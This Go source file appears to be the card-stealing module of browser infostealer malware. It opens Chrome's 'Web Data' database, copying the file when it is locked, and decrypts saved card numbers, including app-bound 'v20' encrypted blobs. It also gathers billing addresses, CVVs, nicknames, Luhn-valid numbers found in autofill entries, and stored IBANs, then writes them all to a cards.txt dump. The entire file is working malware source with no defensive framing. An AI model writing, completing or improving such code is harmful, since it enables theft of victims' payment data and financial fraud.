package main

import (
	"database/sql"
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

func luhnOK2(s string) bool {
	if len(s) < 13 || len(s) > 19 {
		return false
	}
	sum, alt := 0, false
	for i := len(s) - 1; i >= 0; i-- {
		c := s[i]
		if c < '0' || c > '9' {
			return false
		}
		d := int(c - '0')
		if alt {
			d *= 2
			if d > 9 {
				d -= 9
			}
		}
		sum += d
		alt = !alt
	}
	return sum%10 == 0
}

func cardBrand2(n string) string {
	switch {
	case strings.HasPrefix(n, "4"):
		return "visa"
	case len(n) >= 2 && n[:2] >= "51" && n[:2] <= "55":
		return "mastercard"
	case len(n) >= 4 && n[:4] >= "2221" && n[:4] <= "2720":
		return "mastercard"
	case len(n) >= 2 && (n[:2] == "34" || n[:2] == "37"):
		return "amex"
	case len(n) >= 4 && n[:4] == "6011":
		return "discover"
	case len(n) >= 4 && n[:4] == "3528":
		return "jcb"
	case len(n) >= 3 && (n[:3] == "300" || n[:3] == "305" || n[:2] == "36" || n[:2] == "38"):
		return "diners"
	default:
		return "card"
	}
}

func abeValue(blob []byte) []byte {
	if len(blob) > 4 && string(blob[:3]) == "v20" {
		rest := blob[4:]
		if m := abeMaster(rest); len(m) > 0 {
			return m
		}
		if len(rest) == 93 {
			env := make([]byte, 8+len(rest))
			binary.LittleEndian.PutUint32(env[4:], uint32(len(rest)))
			copy(env[8:], rest)
			if m := abeMaster(env); len(m) > 0 {
				return m
			}
		}
	}
	return nil
}
func openDBRO(p string) *sql.DB {
    q := "file:///" + strings.ReplaceAll(strings.ReplaceAll(p, "\x5c", "/"), " ", "%20") + "?mode=ro&_pragma=busy_timeout(4000)"
    db, err := sql.Open("sqlite", q)
    if err != nil {
        return nil
    }
    if err := db.Ping(); err != nil {
        db.Close()
        return nil
    }
    return db
}

func openWebData(live, cp string) (*sql.DB, func()) {
    if db := openDBRO(live); db != nil {
        return db, func() { db.Close() }
    }
    if db := openDB(live); db != nil {
        return db, func() { db.Close() }
    }
    tmp, err := os.MkdirTemp("", "wd")
    if err != nil {
        if db := openDB(cp); db != nil {
            return db, func() { db.Close() }
        }
        return nil, func() {}
    }
    for _, sfx := range []string{"", "-wal", "-shm", "-journal"} {
        if b, e := os.ReadFile(live + sfx); e == nil && len(b) > 0 {
            os.WriteFile(filepath.Join(tmp, "Web Data"+sfx), b, 0o644)
        }
    }
    db := openDB(filepath.Join(tmp, "Web Data"))
    if db != nil {
        db.Exec("PRAGMA journal_mode=WAL")
        db.Exec("PRAGMA wal_checkpoint(TRUNCATE)")
    }
    return db, func() { if db != nil { db.Close() }; os.RemoveAll(tmp) }
}

func dumpCards2(key []byte, live, dbPath, dst string) {
    db, done := openWebData(live, dbPath)
    defer done()
    if db == nil {
        logf("carddb fail %s", live)
        return
    }
    logf("carddb %s", live)
	var out strings.Builder
	n := 0
    scanned := 0
    skipped := 0
    cols := map[string]bool{}
    if pr, e := db.Query("SELECT name FROM pragma_table_info('credit_cards')"); e == nil {
        var cn string
        for pr.Next() {
            if pr.Scan(&cn) == nil {
                cols[strings.ToLower(cn)] = true
            }
        }
        pr.Close()
    }
    hasNick := cols["nickname"]
    hasOrg := cols["origin"]
    hasCvv := cols["cvv"] || cols["card_cvv"]
    sel := "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted, IFNULL(billing_address_id, '')"
    if hasNick {
        sel += ", IFNULL(nickname, '')"
    }
    if hasOrg {
        sel += ", IFNULL(origin, '')"
    }
    if hasCvv {
        sel += ", IFNULL(cvv, '')"
    }
    sel += " FROM credit_cards"
    rows, err := db.Query(sel)
    if err != nil {
        logf("cardq err %v", err)
    }
    if err == nil {
        for rows.Next() {
            scanned++
            var nm, em, ey sql.NullString
            var blob []byte
            var addrID, nick, org, cvv string
            args := []any{&nm, &em, &ey, &blob, &addrID}
            if hasNick {
                args = append(args, &nick)
            }
            if hasOrg {
                args = append(args, &org)
            }
            if hasCvv {
                args = append(args, &cvv)
            }
            if rows.Scan(args...) != nil {
                continue
            }
			if len(blob) > 6 {
				logf("cardblob len=%d head=%x", len(blob), blob[:6])
			}
			num := ""
			if len(blob) > 3 && string(blob[:3]) == "v20" {
				for _, off := range []int{3, 4} {
					if len(blob) > off {
						if m := abeValue(blob); len(m) > 0 {
							num = strings.ReplaceAll(strings.TrimSpace(string(m)), " ", "")
							break
						}
					}
				}
			}
            if len(blob) > 0 {
                s := decryptBlob(key, blob)
                if s == "" {
                    if m := abeMaster(blob); len(m) > 0 {
                        s = string(m)
                    }
                }
                if s != "" {
                    num = strings.ReplaceAll(strings.TrimSpace(s), " ", "")
                }
            }
        skipped++
			if num == "" {
				continue
			}
            addr := ""
            {
                var an, ac, as, ast, az, aco, ap, ae sql.NullString
                if db.QueryRow("SELECT IFNULL(full_name,''),IFNULL(company_name,''),IFNULL(street_address,''),IFNULL(state_name,''),IFNULL(zip_code,''),IFNULL(country_name,''),IFNULL(phone_number,''),IFNULL(email_address,'') FROM addresses WHERE (?='' OR id=?) ORDER BY date_modified DESC LIMIT 1", addrID, addrID).Scan(&an, &ac, &as, &ast, &az, &aco, &ap, &ae) == nil {
                    addr = strings.Trim(strings.Join([]string{an.String, ac.String, as.String, ast.String, az.String, aco.String, ap.String, ae.String}, ", "), ", ")
                }
            }
			tag := ""
			if !luhnOK2(num) {
				tag = " (no-luhn)"
			}
			n++
			out.WriteString(fmt.Sprintf("%s | %s | %s/%s | %s | addr: %s | nick: %s | src: %s | cvv: %s%s\n", cardBrand2(num), num, em.String, ey.String, nm.String, addr, nick, org, cvv, tag))
		}
		rows.Close()
    logf("cardq scanned=%d skipped=%d", scanned, skipped)
	}
    if ar, e := db.Query("SELECT IFNULL(name,''), IFNULL(value,'') FROM autofill"); e == nil {
        var an, av string
        seenAuto := map[string]bool{}
        addr2 := ""
        for ar.Next() {
            if ar.Scan(&an, &av) != nil {
                continue
            }
            dig := strings.Map(func(r rune) rune {
                if r >= '0' && r <= '9' {
                    return r
                }
                return -1
            }, av)
            if len(dig) >= 13 && len(dig) <= 19 && luhnOK2(dig) && (dig[0] == '3' || dig[0] == '4' || dig[0] == '5' || dig[0] == '6') && !seenAuto[dig] {
                seenAuto[dig] = true
                n++
                out.WriteString("autofill | " + dig + " | " + an + "\n")
            }
            ln := strings.ToLower(an)
            if addr2 == "" && (strings.Contains(ln, "address") || strings.Contains(ln, "street") || strings.Contains(ln, "city") || strings.Contains(ln, "zip")) {
                addr2 = av
            }
        }
        ar.Close()
        if addr2 != "" {
            out.WriteString("autofill_addr | " + addr2 + "\n")
        }
    }
	if ib, e := db.Query("SELECT iban, nickname FROM local_ibans"); e == nil {
		for ib.Next() {
			var v, nk sql.NullString
			if ib.Scan(&v, &nk) != nil || v.String == "" {
				continue
			}
			out.WriteString("iban | " + v.String + " | " + nk.String + "\n")
			n++
		}
		ib.Close()
	}
	logf("cards2 n=%d", n)
	if n == 0 {
		return
	}
	for _, p := range []string{filepath.Join(dst, "cards.txt")} {
		os.MkdirAll(filepath.Dir(p), 0o755)
		if f, e := os.OpenFile(p, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644); e == nil {
			f.WriteString(out.String())
			f.Close()
		}
	}
	logf("cards2 %d", n)
}

